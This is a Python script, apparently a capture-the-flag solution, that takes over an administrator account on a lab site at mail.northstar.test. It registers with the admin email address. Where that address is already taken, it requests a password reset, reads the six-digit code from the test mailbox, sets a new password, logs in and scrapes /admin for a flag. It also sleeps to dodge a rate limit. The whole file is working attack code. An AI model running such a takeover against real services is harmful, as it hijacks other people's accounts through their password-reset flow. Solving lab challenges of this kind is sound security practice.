import ns, re, random, time, sys

def getflag(h):
    return [x for x in re.findall(r'[Ff][Ll][Aa][Gg]\{[^}]*\}', h) if 'padding' not in x and 'ui-mono' not in x]

def dash_user(n):
    c,h=n.req("/dashboard"); s=ns.strip(h)
    return s[s.find('Email client')+12:][:200]

def check_admin(n, tag):
    c,h=n.req("/admin"); s=ns.strip(h)
    fl=getflag(h)
    print(f"[{tag}] /admin={c}: {s[s.find('Email client')+12:][:160]}")
    if fl: print(f"[{tag}] >>>>> FLAG: {fl}")
    print(f"[{tag}] dash: {dash_user(n)}")
    return fl

def attempt(emailname):
    em=emailname+"@mail.northstar.test"
    u="sayf%d"%random.randint(10000,99999)
    n=ns.NS()
    ns.openmail(n,emailname)                       # create/open mailbox
    c,h=n.req("/register",{"username":u,"email":em,"password":"Passw0rd1!"})
    rs=ns.strip(h)
    if "Too many" in rs:
        print(f"[{em}] RATE LIMITED"); return None
    if "already registered" in rs.lower():
        print(f"[{em}] TAKEN -> real account exists; resetting it")
        newpw="Clmb_%s_9!"%emailname
        n2=ns.NS()
        n2.req("/api/reset/request",{"email":em})
        s=ns.strip(ns.readmail(n2,emailname))
        pairs=re.findall(r'code is (\d{6})\. It expires in 5 minutes and can be used once\.\s*(\d{4}-\d{2}-\d{2} \d{2}:\d{2}:\d{2})', s)
        if not pairs: print(f"[{em}] no reset code"); return None
        pairs.sort(key=lambda x:x[1]); code=pairs[-1][0]
        c,h=n2.req("/reset/complete",{"email":em,"code":code,"password":newpw})
        if "Password changed" not in ns.strip(h):
            print(f"[{em}] reset rejected"); return None
        n3=ns.NS(); n3.req("/login",{"email":em,"password":newpw})
        return check_admin(n3, em+"(reset)")
    if "Verify" not in rs:
        print(f"[{em}] register blocked: {rs[rs.find('Email client')+12:][:90]}"); return None
    # free email -> claim it
    mh=ns.readmail(n,emailname); m=re.search(r'code is (\d{6})',mh)
    if not m: print(f"[{em}] no OTP"); return None
    n.req("/verify",{"username":u,"code":m.group(1)})
    print(f"[{em}] CLAIMED as user={u}")
    return check_admin(n, em+"(claim)")

if __name__=="__main__":
    wait=int(sys.argv[1]) if len(sys.argv)>1 else 560
    print("sleeping %ds to clear mailbox rate limit..."%wait); sys.stdout.flush()
    time.sleep(wait)
    for name in ["admin","administrator"]:
        fl=attempt(name)
        if fl:
            print("SOLVED via", name, fl); break
        time.sleep(2)
